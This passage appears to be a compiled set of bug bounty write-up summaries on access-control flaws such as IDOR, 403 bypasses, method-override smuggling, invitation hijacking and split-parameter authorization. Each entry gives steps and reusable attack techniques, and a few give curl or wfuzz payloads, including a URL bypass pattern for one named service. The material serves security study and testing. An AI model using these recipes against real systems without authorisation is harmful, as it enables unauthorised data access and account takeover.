5. Anomaly worth noting: after the exploit the account kept its premium features, was not locked, and the trial counter ran in REVERSE.
6. Reported and rewarded EUR 50 (low).
7. Technique: (1) for every resource endpoint the UI only reads (GET /users/, /profile, /account), replay it with DELETE/PUT/PATCH - hidden REST methods routinely exist server-side without UI exposure; (2) account deletion + same-email re-registration resets trial/entitlement state - a business-logic reset vector on any freemium product.

Root cause: The profile resource accepts a DELETE method that is not exposed in the UI, and account recreation with the same email grants a new premium trial, allowing unlimited entitlement cycling.

> Source: https://r4v3n0r.medium.com/low-unintended-feature-exploiting-an-invisible-delete-function-for-temporary-premium-access-909812add8eb

---

## Approval-gated login - the 403 wall is only the redirect, admin paths from robots.txt open directly

**Target:** example.com application (Bug Zero)

**Severity/Bounty:** Critical (CVSS v4.0 9.3)

1. Register a new account at /signup/ and log in at /login/.
2. The login lands on a 403 page: 'contact an administrator to approve your account' - the account is pending approval.
3. Read https://example.com/robots.txt - it lists several URLs (admin paths among them).
4. Request those URLs directly with the unapproved session: the administrative pages load WITHOUT any approval - full admin dashboard access as an unapproved user.
5. Impact: access to confidential admin data, data manipulation, and execution of administrative actions.
6. Report as Broken Access Control (CVSS v4.0 9.3 Critical).
7. Technique: (1) when an application gates you behind an approval/verification wall, the gate is often implemented ONLY as the post-login redirect - directly navigating to known app URLs (from robots.txt, sitemaps, JS routes) bypasses it; (2) always read robots.txt on approval-gated apps: it hands you the path inventory to test; (3) 'pending' states are a distinct authz tier - test every role tier including the unapproved one.

Root cause: The approval gate was enforced only as a login-redirect, without server-side role checks on the administrative routes, so unapproved accounts could open admin pages directly.

> Source: https://adarshkrduaby.medium.com/discovering-a-critical-vulnerability-in-application-the-journey-of-an-accidental-admin-1aebe9d31e09

---

## Cookie-NAME authorization - rename audi_accesstoken to bently_accesstoken and keep your own JWT

**Target:** multi-organization customer-data application (redacted program)

**Severity/Bounty:** cross-organization data access (critical-class)

1. Map the multi-org rule: employees log in with their organization's credentials (e.g. Audi vs Bentley under one parent) and must only access their OWN organization's customer data.
2. Capture the data request: GET /data/{organization}/users/{user_id} with a per-organization cookie: audi_accesstoken=<JWT> (the JWT payload carries organization:audi, permissions r,w).
3. Try the direct IDOR first: change the URL from /data/audi/users/122 to /data/bently/users/122 - response: 'Unauthorized' (the token is checked).
4. Try JWT tampering: decode the JWT, change organization to bently and alg to none, re-sign/strip - response: 'MODIFIED TOKEN' (signature verification works). The app looks solid.
5. Look at the COOKIE NAMES instead: Audi sessions use audi_accesstoken=, Bentley sessions use bently_accesstoken=. The application apparently selects which token to verify based on the cookie NAME.
6. The bypass: rename the cookie from audi_accesstoken to bently_accesstoken - keep YOUR Audi JWT value completely unchanged - and request /data/bently/users/122.
7. The Bentley user data returns while logged in as an Audi employee: authorization was keyed on the token name, not the token's contents.
8. Technique: (1) when an app issues DIFFERENTLY-NAMED session cookies per organization/tenant/brand, the auth middleware often looks up the token BY NAME - swapping the cookie name (with your own valid token value) is a distinct bypass class, cheaper and more reliable than JWT tampering; (2) negative results on alg:none and payload tampering do NOT close the case - the check that validates the signature may not be the check that selects the identity; (3) test the full matrix: URL org x cookie name x token value - the bug lives in combinations, not single fields.

Root cause: The authorization logic selected and trusted the session token based on the cookie NAME (per-organization cookie naming) without cross-checking the organization claim inside the token, so renaming the cookie to another organization's token name granted cross-organization data access.

> Source: https://thehemdeep.medium.com/breaking-business-logic-part-42-4-2-d8509ef70436

---

## PATCH unlocks DELETE - method sequencing on a role object bricks the assigned user

**Target:** public bug bounty program (org-based, custom roles)

**Severity/Bounty:** awarded within a week ($$$)

1. The org has Owner, Admin and Member roles; the Owner creates a custom role (e.g. Test) and assigns it to User 3. Admins can reach the role section but cannot delete roles.
2. With the Admin account, send the role deletion directly: change the GET to DELETE on the role endpoint - blocked: the system refuses to delete a role while a user still has it.
3. Note the response advertises other allowed methods on the object; try each - PATCH on the role returns the role's information.
4. After the PATCH, send DELETE again - 204 No Content: the role is deleted from the Admin account, which could not delete roles through the UI.
5. Impact on User 3 (who held the deleted role): every page load now errors - the user is completely locked out of the website.
6. Technique: (1) when a DELETE is refused for state reasons (object in use), try the other advertised methods first - a PATCH/PUT can transition the object into a state where the DELETE succeeds (method sequencing as a state-machine bypass); (2) UI-hidden operations (Admin cannot delete roles) are often enforced only in the UI - replay the raw HTTP methods; (3) deleting a role or permission object that is still ASSIGNED breaks the assigned users' access entirely - a deletion privesc/DoS hybrid, always demonstrate from the victim account.

Root cause: The role deletion endpoint enforced the Admin restriction inconsistently and allowed deletion of a role still assigned to a user after a PATCH transitioned the object, leaving the assigned user with a dangling role and no access.

> Source: https://sayedv2.medium.com/how-i-discovered-authentication-bypass-that-blocks-users-from-accessing-the-website-93140fa180ac

---

## id=0 on the user-edit endpoint - create-with-arbitrary-role from a view/edit-only account

**Target:** billing software for businesses (free-trial SaaS)

**Severity/Bounty:** high, $500

1. The users page /company/users lists users with sequential IDs; each user is edited at /company/users/edit/<id>.
2. First flaw: after deleting an invited user, their profile is still accessible at /company/users/edit/<id> - deleted objects remain editable.
3. Second flaw: change the id to 0 on the edit endpoint - an EMPTY profile renders (all fields blank); fill in Name, Email, Role and SAVE - a new user is created and an invite email is sent (creation through the edit-only endpoint).
4. Build the escalation: create a custom role with ONLY View Users + Edit Users permissions and invite user2 with it (no user-creation permission).
5. Login as user2, open any user's edit page, change the id to 0, fill the empty profile and assign the ADMINISTRATOR role - SAVE.
6. The low-privileged user2 creates a new Administrator; the invited user signs in with full admin control of the organization dashboard - complete takeover.
7. Technique: (1) try id=0 (and other sentinel values) on edit endpoints - an empty-record render that SAVES is a creation primitive hiding inside an update path, and update paths often lack the create-permission check; (2) the role/permission fields inside the created record are attacker-set - assign the highest role to manufacture the impact; (3) build the chain with a minimal-permission custom role so the authorization gap is undeniable; (4) do not report the first flaw - stale-object access or zero-id creation alone reads low; the chained escalation is the report.

Root cause: The user-edit endpoint created records on save when given an unset id (0) without checking the caller's user-creation permission, and accepted an attacker-chosen role for the new record, allowing a view/edit-only user to mint an Administrator.

> Source: https://kumarmohank889.medium.com/how-i-earned-500-bounty-for-privilege-escalation-vulnerability-c42977abcc52

---

## Moodle external functions - the RPC layer with a second authorization model

**Target:** Moodle-based app (long pentest; real exploitations)

**Severity/Bounty:** real pentest findings (PII exposure + student curriculum tampering)

1. Moodle apps funnel most operations through POST /lib/ajax/service.php with: sesskey (CSRF), methodname (the external function to call), args (JSON arguments) - a universal RPC endpoint exposing hundreds of built-in external functions (user search, dynamic table content, course/curriculum CRUD).
2. Function inventory: docs.moodle.org/dev/Web_service_API_functions (may be incomplete); the app's Burp history shows the functions the UI actually uses; CUSTOM external functions implemented by the app's developers are invoked the same way and are the juicier targets (custom code gets less review than Moodle core).
3. To figure out how to invoke an undocumented function, use the Moodle source on GitHub: search the function name - repository.js shows the arguments; services.php shows the class name and the capabilities required; the UNIT TESTS (e.g. get_test.php) are the real documentation - they contain the exact JSON argument shapes (dummy data, sort arrays, table identifiers).
4. Worked example: core_table_get_dynamic_table_content with uniqueid user-index-participants-<courseId> and sortdata [{"sortby":"firstname","sortorder":"ASC"}] returns a formatted HTML table of all course participants - names, userIds, email addresses, roles.
5. The authorization gap: direct PHP module access is governed by ROLES (student/teacher/admin), while external functions are governed by CAPABILITIES - a disconnected second model. Roles can be hardened (e.g. profile viewing removed from students) while the capability set still grants the same data through external functions.
6. Exploitation strategy: map everything your user cannot view/add/edit/delete in the UI, then find the external function performing the same operation and call it directly through service.php.
7. Real-world results: (a) a hardened custom role that blocked profile viewing was bypassed via core_table_get_dynamic_table_content - participant PII (names, emails, userIds, roles); (b) custom curriculum delete/update functions intended for admins/teachers were callable by students.
8. Technique: (1) treat /lib/ajax/service.php as the app's shadow API - enumerate it even when the UI is locked down; (2) unit tests in the vendor's public repository are the API documentation when docs are missing; (3) dual authorization models (roles vs capabilities, UI vs web service) are where broken access control lives - audit the mapping between them; (4) custom external functions inherit the invocation pattern but not the security review.

Root cause: Moodle authorizes direct module access by role but external-function calls by capabilities, and apps that harden roles without auditing the capability requirements of external functions leave the same operations reachable through /lib/ajax/service.php.

> Source: https://medium.com/@dub-flow/hacking-moodle-apps-via-external-functions-1fc88a6d697c

---

## Contradictory registration parameters - role read from one field, validation from another

**Target:** housing website (main site + subdomain sub-service)

**Severity/Bounty:** $13,500 total ($12,000 IDOR + $1,000 file IDOR + $500 XSS)

1. Housing website: a main site where accounts are host or customer (privilege levels), plus a subdomain sub-service whose functionality depends on the main account's role.
2. Signal: the host registration path was COMPLETELY BROKEN - every valid HostId was rejected - meaning no hunter had ever created a host account and the host-only surface was untrodden.
3. The registration body for a host: IsHost=1&HostId=123&Email=test%40test.com; for a customer: IsHost=0&Email=test%40test.com (no HostId supplied).
4. The server's logic: the role is decided by whether a HostId EXISTS in the request, but the HostId validity search runs only when IsHost=1. So the mixed combination IsHost=0&HostId=123&Email=... registers a HOST account with an arbitrary invalid HostId - bypassing the broken validation entirely.
5. That unlocked 4 host-only features. One was a form-submission feature: each submitted form gets a 3-character unique ID in the URL with no access control - public IDOR over forms containing confidential data pulled from the main site ($12,000).
6. Chain: the account name field was self-XSS (visible only to self); because the IDOR lets anyone view your form (where the name renders), the self-XSS becomes reflected XSS for anyone lured to the form URL ($500).
7. The form's file upload served each file at a separate unguarded link - a second IDOR over uploaded files ($1,000).
8. Technique: (1) when a registration or role form carries multiple role-related parameters, submit MIXED combinations (both present, one absent, contradictory values) - the role decision and the validation often read different fields; (2) a completely broken registration path is a gift: it means that role's attack surface is unexplored - find the parameter combination that slips past the malfunction; (3) IDOR converts self-XSS into reflected XSS - when a private field renders on an IDOR-able page, chain them.

Root cause: The registration handler determined the host role from the mere presence of a HostId parameter while validating the HostId only when IsHost=1, allowing contradictory parameter combinations to create host accounts with unvalidated IDs; host-only form and file objects were then served on unauthenticated 3-character IDs.

> Source: https://infosecwriteups.com/how-i-got-my-first-13500-bounty-through-parameter-polluting-hpp-179666b8e8bb

---

## When the 403 battery fails - mutated path payloads, then fuzz behind the bypass prefix

**Target:** public program (go.target.com, hidden subdomain)

**Severity/Bounty:** staging environment access + user enumeration

1. Vhost fuzzing (wfuzz with 'Host: FUZZ.target.com' against the apex, subdomains-top1million wordlist) surfaced go.target.com - answering 403.
2. The standard 403-bypass battery (Dheerajmadhukar's 4-ZERO-3, all classic path tricks) failed to crack it.
3. Built a custom runner (FOUR-ZERO-THREE) that mutates path payloads with Radamsa (--use-radamsa) plus encoding options - generating far more path variants than any static list contains.
4. A mutated payload landed: curl -k 'https://go.target.com///.///........////......../ʷ./../' - the path mixes multi-slashes, dot-segments, dot-dot traversal AND a Unicode character ('ʷ', modifier letter small w) inside the path. Response: 200 OK with the title tag reading '... | STAGING ENV' - the bypass had reached a staging environment behind the 403.
5. Enumerate BEHIND the bypass: run content fuzzing with the working bypass path as the PREFIX - wfuzz -w common.txt 'https://go.target.com///.///........////......../ʷ./../FUZZ' --hc 404 - which found /users, an endpoint listing the main site's users (user enumeration).
6. Technique: (1) when the static 403 battery exhausts, mutate it - Radamsa over path strings produces normalization combinations no list contains, and Unicode homoglyphs inside path segments ('ʷ' for 'w') are accepted by some frontends that then normalize differently than the origin; (2) a landed 403 bypass is a PREFIX, not just a page - all content behind the gate is discoverable by appending FUZZ to the bypassing path itself; (3) check the response title and body for STAGING/DEV markers after any bypass - you may have reached a parallel environment with weaker controls.

Root cause: The edge's 403 enforcement did not survive exotic path normalization (multi-slash, dot-segment, traversal and Unicode characters), and the origin behind it served a staging environment whose endpoints exposed user data without authorization.

> Source: https://ay0ub-n0uri.medium.com/a-critical-403-bypass-vulnerability-lead-to-a-staging-environment-with-user-enumeration-25b94ebadcfa

---

## Cross-organization role-ID injection in member-edit - assign the victim org's admin role from your own org

**Target:** public BBP multi-tenant platform (organizations, groups, per-org roles)

**Severity/Bounty:** triaged P1, accepted P2 (OrgAdmin in the victim organization)

1. Learn the ID model: organizations, groups and roles all have serialized IDs; every org gets the same role set with different consecutive IDs (OrgAdmin: 3333, AccountAdmin: 3334, RegularUser: 3335 style); a regular user can view their OWN role ID even without access to the roles section - and role IDs are consecutive, so OrgAdmin = RegularUser + 2.
2. Set up the dual membership: victim invites attacker-account-one as a regular user with "access all groups" (group ID 0 - the default value in every org; the backend validation blocks cross-group invites otherwise); attacker-account-two (owner of a separate org) invites attacker-account-one into the attacker org too.
3. With attacker-account-one a member of BOTH orgs, open attacker-account-two's member-edit function and edit attacker-account-one.
4. Send the edit-user request carrying all attacker-org context (group ID, org data) but swap ONLY the role ID to the victim org's OrgAdmin role ID (derived by offset from the visible role ID, or recovered from Burp history by searching the attacker's role ID within the victim org's traffic).
5. The edit succeeds: attacker-account-one becomes OrgAdmin in the VICTIM's organization.
6. Technique: (1) on multi-tenant platforms, role/group objects are often org-scoped but not validated against the org of the membership being edited - a member-edit authorized in org A can reference org B's role object; (2) serialized/consecutive role IDs let a regular user derive privileged role IDs they cannot list (own role ID +/- small offsets); (3) the membership usually must exist in both orgs (dual membership) for the edit to pass validation - get invited to the victim org first; (4) also test the role-deletion variant: deleting a role in the right conditions leaves a member roleless, which can unlock assigning otherwise-forbidden roles.

Root cause: The member-edit endpoint validated the caller's authorization within the attacker's organization but did not bind the role ID to that organization, so a request could edit a dual-member's role using the victim organization's OrgAdmin role object; consecutive serialized role IDs additionally let the unprivileged attacker derive the admin role ID.

> Source: https://medium.com/@Ahmex000/idor-is-easy-you-may-dont-know-the-longest-privesc-i-ve-ever-faced-on-public-bbp-1bf67cd699d8

---

## Hijack the pending object in a multi-step third-party linking flow - complete the victim's unfinished calendar link with attacker-chosen settings

**Target:** private SaaS program (calendar feature with Google Calendar sync)

**Severity/Bounty:** EUR 300 (escalated from a duplicate)

1. First bug (duplicate): the calendar-visibility endpoint PATCH /calendars/<CALENDAR_ID> with {"calendar":{"access":"public"}} let any user flip another user's calendar to public - reported, marked duplicate.
2. Escalate the duplicate: map the multi-step linking flow instead of dropping it - "Sync Google Calendar" = (1) OAuth sign-in, (2) return to the app and select which calendar + privacy setting, (3) synchronization runs.
3. Spot the intermediate state: linked calendars are stored in a PENDING state between step 1 and step 2 (a Google account may own multiple calendars, so the app waits for the selection); a calendar also returns to pending if it gets disconnected.
4. Test the finalization endpoint for its own access control: PATCH /calendars/<CALENDAR_ID>/select with body {"interview_calendar":{"externalCalendarId":"<CALENDAR_NAME>","access":"public"}} - swapping CALENDAR_ID and externalCalendarId to the VICTIM's pending calendar lets the attacker complete the linking on the victim's behalf.
5. The attacker selects ANY personal calendar connected to the victim's Google account and sets visibility to public - all the victim's events become readable.
6. Technique: (1) when a bug comes back duplicate, dig where the other researcher stopped - enumerate EVERY stage of the same feature (every step of a multi-step process is a new potential bug); (2) intermediate states (pending/unfinalized objects) are a distinct attack tier: objects created at step 1 but not yet finalized at step 2 often have weaker ownership on the finalization endpoint; (3) third-party linking flows (calendars, mailboxes, cloud drives, Slack workspaces) are prime pending-object targets - the finalize/select step decides WHICH external resource gets bound, so hijacking it binds the victim's resource with attacker-chosen visibility.

Root cause: The calendar-linking completion endpoint (/select) did not verify that the caller owned the pending calendar record, so an attacker could finalize another user's pending Google Calendar link, choosing which of the victim's calendars to bind and setting its visibility to public.

> Source: https://medium.com/@saltify/escalating-a-duplicate-access-control-bug-to-hijack-google-calendar-accounts-for-a-300-bounty-a5358cfc868f

---

## Signed-URL enforcement is per-rendition - HLS playlist path variant (m3u8 + ts segments) bypasses the signature check on premium media

**Target:** Blinkist (hls.blinkist.io on S3/R2-style object storage; publicly disclosed after ignored responsible disclosure)

**Severity/Bounty:** high (free access to all premium audiobooks; unpaid - public disclosure)

1. Note how the platform serves premium media: signed URLs with expiry+signature, e.g. hls.blinkist.io/content/<book-id>/en/default.m4a?verify=<timestamp>-<signature>.
2. Confirm the check works on the canonical rendition: request the .m4a without/with an invalid signature - it 403s properly.
3. Enumerate the object IDs from the platform's public API (api.blinkist.com/v4/books?limit=100&skip= - 7600+ book IDs).
4. Change the path to an ALTERNATE RENDITION of the same object: /content/<id>/en/default.m4a -> /content/<id>/en/default/v0/br.m3u8 (the HLS playlist variant) - served WITHOUT any signature check, unauthenticated.
5. The m3u8 is only a playlist: it references .ts media segments in the same directory (/default/v0/seq0.ts, seq1.ts ...) - also unauthenticated; download the parts.
6. The same rendition swap works across every content mount: /content, /shows, /subtitled, /audiogram, /external.
7. Technique: (1) signed-URL authorization is typically enforced per PATH PATTERN, not per object - enumerate every rendition/format variant of the protected object (progressive m4a/mp4 vs HLS m3u8+ts vs DASH mpd+m4s, quality tiers under /v0/, /v1/ subdirs) and test each for the signature requirement; (2) HLS deployments on S3/Cloudflare R2 routinely sign the progressive file but leave the playlist and segments public - the playlist handed to premium players must be readable, and ACLs are forgotten on siblings; (3) pair with the platform's public catalog API to enumerate all object IDs for mass impact; (4) where a program ignores disclosure, a documented public case study is the escalation path this author chose.

Root cause: The CDN/object-storage layer enforced the verify-signature only on the progressive .m4a path pattern, while the HLS renditions (m3u8 playlists and .ts segments) of the same premium objects were stored without access restrictions, so swapping the rendition path bypassed payment-tier authorization entirely.

> Source: https://medium.com/@rstuv/unauthorized-access-to-blinkist-premium-audiobooks-a-case-study-8b3d7e6c3c17

---

## Newly shipped sections missing from the permissions list are default-allow - read-only users can create in them

**Target:** private HackerOne program with granular per-function role permissions

**Severity/Bounty:** three rewards: $2,400 + $1,000 + $782

1. Map the target's permission model: every function/section of the application appears in a per-role permissions list (e.g. the Application Keys section is listed and controllable).
2. Create/use a least-privileged account (read-only) and walk EVERY section of the app, noting which sections are new or recently shipped.
3. For each new section, check whether it appears in the permissions list / role matrix at all - sections missing from the enumeration have NO restrictions applied (default-allow).
4. As the read-only user, attempt a CREATE operation in the unlisted section - success means the permissions system never covered it.
5. Report; then repeat on the next app update - new functions are added without updating the permissions matrix, so the gap re-opens with every release (three consecutive findings on one target this way).
6. Technique: (1) permission systems that ENUMERATE protected functions per role fail open for anything not enumerated - newly shipped sections are the prime targets; (2) re-visit targets after feature releases and diff the section list against the permissions matrix; (3) test with the least-privileged role first (read-only) - if it can create, every intermediate role can too.

Root cause: The role-based permission system restricted functions by enumerating them per role, but newly added sections were not registered in the permissions list, leaving them unrestricted (default-allow) for all roles including read-only users.

> Source: https://medium.com/@robert0/discovering-3-in-a-row-bac-read-only-vulnerabilities-total-4-182-59c93b753eb8

---

## Org chat message-send endpoint - swap the channel ID to post into a secret channel and the message renders as the other participant

**Target:** organization chat platform, bug bounty program ($500, accepted and fixed)

**Severity/Bounty:** $500 (integrity: impersonating a super admin inside a private channel)

1. Map the org chat model: multiple roles (super admins + low-privileged users); two super admins maintain a SECRET channel for private chat.
2. As a low-privileged org member, open Burp and send a normal chat message to another member - capture the message POST request.
3. Enumerate channel access: the same endpoint (or its list variant) exposes ALL organisation channel IDs to any org member, including the super admins' secret channel - the channel ID is the only capability check that never happens.
4. In the captured POST, swap the channel ID for the super admins' secret channel ID and send - the message posts successfully into the private channel.
5. Observe attribution: the injected message renders as APPLE TESTER-1 (one of the super admins) - the endpoint derives the displayed sender from the channel/request context instead of binding it to the authenticated session, so the low-privileged attacker speaks AS the super admin inside their private channel.
6. Report both primitives together: unauthorised write into a private channel + sender spoofing = impersonation of privileged users ($500, accepted, fixed).
7. Technique: (1) in org-scoped chat systems, enumerate channel IDs org-wide before anything else - visibility and write access are often gated only by knowing the ID; (2) when testing message-send endpoints, always target a channel where YOU are not a participant and check WHO the message is attributed to - attribution failures turn a plain IDOR into impersonation; (3) capture the legitimate request from a low-priv session and change only the channel ID (one variable at a time); (4) secret/private channels shared by admins are the highest-impact target for this shape.

Root cause: The chat message-send endpoint authorised posts purely by channel ID (enumerable org-wide) without checking channel membership, and attributed the posted message to a channel participant rather than the authenticated sender, allowing a low-privileged org member to write into the super admins' private channel and impersonate one of them.

> Source: https://kullaisec.medium.com/when-apis-trust-too-much-chat-impersonation-through-broken-auth-bug-bounty-write-up-kullai-943abecaa34d

---

## GitHub Classroom assignment invitation links are bearer capabilities - archived links grant private student repos and emails to any account

**Target:** GitHub Classroom (classroom.github.com; member-only write-up - core facts from the visible portion, detailed steps behind the wall)

**Severity/Bounty:** private repository access, student emails, student impersonation (no verification)

1. Collect historically-exposed endpoints on public domains (the author used gau) - notice many indexed URLs pointing to https://classroom.github.com/a/... (GitHub Classroom assignment invitation links).
2. Open one of the archived invitation links in an incognito session while signed in with a fresh, unaffiliated GitHub account.
3. The invitation link acts as a BEARER CAPABILITY: possession alone (no email-domain check, no roster verification, no auth beyond any GitHub login) accepts you into the classroom assignment.
4. Access granted: the private student assignment repositories, student emails and academic data become reachable, and the account can operate as (impersonate) university students in the classroom context.
5. Technique: (1) shareable invitation/assignment links are secrets-as-capabilities - check what possession of the link alone authorises, from a completely unaffiliated identity; (2) invitation links leak en masse through archival/indexing pipelines - harvest historical URLs for /a/ or invite-shaped paths on collaboration platforms and test each as an unaffiliated user; (3) the trust-model framing ("relies on secrecy instead of control") is the reportable root cause even with no injection anywhere; (4) impact = private repos + PII + identity impersonation in an education context.

Root cause: GitHub Classroom authorised assignment participation purely by possession of the invitation link (secrecy as the control) without binding acceptance to the invited roster, domain or identity, and the links persisted in indexed/archived public URLs, granting any GitHub account access to private student repositories and academic data.

> Source: https://vanshal.medium.com/bearer-tokens-broken-trust-and-github-classrooms-flawed-design-8d616adb7ee5

---

## Google Groups attachment restriction enforced on the web UI only - email posting carries attachments through

**Target:** Google Groups (Google VRP; marked duplicate)

**Severity/Bounty:** duplicate (members bypass owners-only attachment policy)

1. Find a group permission setting that restricts an action by role: Google Groups' "Attach files" setting set to "only group owners can upload attachments".
2. Confirm the restriction works on the PRIMARY channel: as a regular member, the web UI blocks attaching files to posts.
3. Enumerate alternate submission channels for the SAME operation: with "Allow Email Posting" enabled, members can post by emailing groupname@googlegroups.com.
4. Send an email to the group address with a file attached as a regular member: the message posts to the group WITH the attachment - the attachment restriction is never enforced on the email-ingestion path.
5. Technique: (1) every role-restricted action must be tested through EVERY channel that can perform it (web UI, email gateway, API, mobile app, import/sync) - permission checks are frequently implemented per-channel, not at the action layer; (2) group/mailing-list products are especially prone: the email gateway is a legacy ingestion path that post-dates newer permission settings; (3) frame impact for closed/sensitive enterprise groups (malicious file delivery into a trusted space).

Root cause: Google Groups enforced the owners-only attachment permission on the web upload path only, while the email-posting ingestion channel accepted member emails with attachments without checking the attachment policy.

> Source: https://ph-hitachi.medium.com/bypass-file-attachment-restrictions-in-google-groups-via-email-posting-bug-bounty-5d96fe39e46d

---

## Frontend blocks POST but passes OPTIONS - X-Http-Method-Override header reaches the blocked handler

**Target:** private HackerOne program (api.[redacted].com; frontend method filtering + backend override header support)

**Severity/Bounty:** access-control bypass demonstrated (handler reached with validation error proving execution)

1. Hit a sensitive endpoint directly with POST - the frontend slams a 403 (method-level gatekeeping at the edge).
2. Probe which verbs the edge lets through: OPTIONS passes unfiltered (preflight-style handling never blocks it).
3. Resend the request as OPTIONS with the body and headers intact, adding X-Http-Method-Override: POST.
4. The backend honours the override header and routes the request to the POST handler - proof: the response changes from the edge 403 to a 400 field-validation error ("username: must not be null"), showing the application's POST logic executed.
5. Technique: (1) when an edge/filter blocks a method, enumerate the verbs it DOES pass (OPTIONS, HEAD, TRACE) and pair each with method-override headers (X-Http-Method-Override, X-HTTP-Method-Override, X-Method-Override) plus the _method body parameter - the override is honoured by the backend while the edge only sees the allowed verb; (2) a 400 validation error after the swap is the proof the blocked handler ran - the validation message leaks which handler processed it; (3) the mismatch only exists because two layers parse the method differently - test every method-restricted endpoint through every override channel.

Root cause: The frontend access-control layer filtered requests by HTTP method (blocking POST) while the backend framework honoured the X-Http-Method-Override header to select the real handler, so a blocked method could be smuggled through an allowed verb (OPTIONS).

> Source: https://ayushkr12.medium.com/smuggling-my-way-past-frontend-filters-a-fun-find-on-hackerone-4424dad3a16e

---

## Pending-invitation IDs leak via GraphQL and acceptance binds any token - pre-ATO signup turns a Guest into workspace Admin

**Target:** drag-and-drop website builder platform (workspace roles Owner/Admin/Publisher/Editor/Guest; HackerOne, marked duplicate)

**Severity/Bounty:** duplicate (Guest -> Admin privilege escalation chain)

1. Map the role model: workspaces with Owner/Admin/Publisher/Editor/Guest; invitations to a workspace carry the invited role.
2. Confirm the pre-ATO precondition: signup grants immediate account access WITHOUT email confirmation (the confirmation email is sent but not enforced).
3. As a Guest, enumerate pending invited users in the workspace UI - invited-but-unregistered users are visible to low-privilege members.
4. Find the excessive data exposure: a GraphQL query (UserSettingsWorkspace) returns workspace details including INVITED USERS WITH THEIR INVITATION IDs.
5. Obtain the invitation-acceptance mutation (via GraphQL introspection or a captured request): it requires only the invitation ID and an authorization token - it never verifies the token belongs to the invited email.
6. Chain: register with the INVITED victim email (no confirmation needed) to mint a valid token for that identity; extract the invitation ID from the GraphQL response; call the acceptance mutation with your token plus the invitation ID - you join the workspace with the invited role (Admin).
7. Consolidate: remove the original invited email from the workspace and re-invite your own email at Admin level to fully own the seat.
8. Technique: (1) PENDING invitations are objects - enumerate them through every workspace/settings GraphQL query and API response; the invitation ID is the capability; (2) test whether invitation acceptance binds the ACCEPTOR IDENTITY to the invited email or just requires the ID plus any authenticated token - the latter is bearer-style acceptance; (3) unconfirmed-signup flows (email not required for access) are the pre-ATO half of the chain - register AS the invited email to legitimize your token; (4) report the full composition (exposure + weak binding + unconfirmed signup), not the pieces - individually they grade informative.

Root cause: The invitation-acceptance mutation validated only possession of the invitation ID and a valid session (not that the session's identity matched the invited email), while a GraphQL query exposed pending invitation IDs to low-privileged workspace members, and account creation did not require email confirmation - allowing a guest to register as an invited email, read the invitation ID, and accept an Admin invitation.

> Source: https://medium.com/@kroush333/from-guest-to-admin-chaining-pre-account-takeover-with-privilege-escalation-fe970e80cd25

---

## Authorization checks the query string while the data layer reads the JSON body - send your ID in one location, the victim's in the other

**Target:** redacted program (Django frontend API proxying requests to an internal Flask service)

**Severity/Bounty:** $5,000 (horizontal authorization bypass, any user's data)

1. Identify the architecture: a Django frontend /user endpoint performs the authorization check and then proxies the request as-is to an internal Flask service for data handling.
2. Map where each layer sources user_id: Django's check uses request.GET.get("user_id") (QUERY STRING only); Flask's handler uses request.get_json(force=True).get("user_id") (JSON BODY, force-parsed even on a GET request).
3. Craft the split-source request: GET /user?user_id=1234 (your own ID - passes Django's ownership check) with Content-Type: application/json and body {"user_id": 9999} (the victim's ID).
4. Django authorizes 1234 and forwards the request unchanged; Flask force-parses the JSON body, ignores the query string, and returns user 9999's private data.
5. PoC: curl -X GET "https://target.com/user?user_id=1234" -H "Content-Type: application/json" -d '{"user_id": 9999}' -> {"user_id_used": 9999, "data": "Private data for user 9999"}.
6. Technique: (1) whenever a gateway/proxy service performs authorization and a backend service parses parameters, map WHICH LOCATION each reads (query string, JSON body, form body, headers, path) - any disagreement between them is a bypass primitive; (2) send the SAME logical parameter in TWO different locations with different values: yours in the checked location, the victim's in the one the data layer prefers; (3) get_json(force=True) is the classic Flask enabler - it parses a JSON body even on GET requests where the frontend never looks for one; (4) this is HTTP parameter pollution across service boundaries - same-name parameters in different sources resolve differently per framework; (5) reproduce with a minimal curl showing the used ID mismatching the authorized ID.

Root cause: The Django frontend validated user_id from the query string while the Flask backend (using request.get_json(force=True)) trusted the user_id from the JSON body, so supplying different values in the two locations bypassed the ownership check entirely.

> Source: https://medium.com/@pranshux0x/5-000-authorization-bypass-via-parameter-parsing-mismatch-django-flask-6f0f748db6be
